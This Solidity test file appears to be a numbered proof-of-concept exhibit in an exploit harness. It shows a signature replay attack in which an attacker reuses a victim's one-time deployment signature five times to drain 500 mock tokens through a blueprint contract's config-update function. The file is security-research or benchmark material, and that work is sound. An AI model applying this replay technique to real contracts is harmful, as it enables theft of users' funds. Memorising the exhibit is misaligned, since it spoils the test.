// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(alice);

        bytes32 pid = keccak256("project-replay");
        vm.prank(alice);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );

        string memory cfg = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.startPrank(bob);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, requestID, cfg, sig
            );
        }
        vm.stopPrank();
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(beforeBal - afterBal, 5 * 100e18, "replay did not drain victim");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
